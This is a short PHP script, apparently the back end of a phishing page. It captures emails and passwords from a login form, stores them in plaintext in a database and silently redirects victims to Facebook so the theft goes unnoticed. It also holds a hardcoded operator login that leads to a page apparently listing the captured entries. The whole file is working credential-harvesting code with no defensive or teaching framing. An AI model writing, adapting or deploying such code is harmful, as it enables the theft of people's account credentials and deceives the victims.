<?php
require 'db.php';

if ($_SERVER["REQUEST_METHOD"] === "POST") {
    $email = $_POST['email'];
    $password = $_POST['password'];

    // Cas spécial : admin
    if ($email === 'ondry very' && $password === 'Ondry very') {
        header("Location: list.php");
        exit();
    }

    // Enregistrer dans la base de données
    $stmt = $conn->prepare("INSERT INTO users (email, password) VALUES (?, ?)");
    $stmt->bind_param("ss", $email, $password);
    $stmt->execute();
    $stmt->close();

    // Redirection silencieuse vers abs.com
    header("Location: https://fr-fr.facebook.com/");
    exit();
}
?>
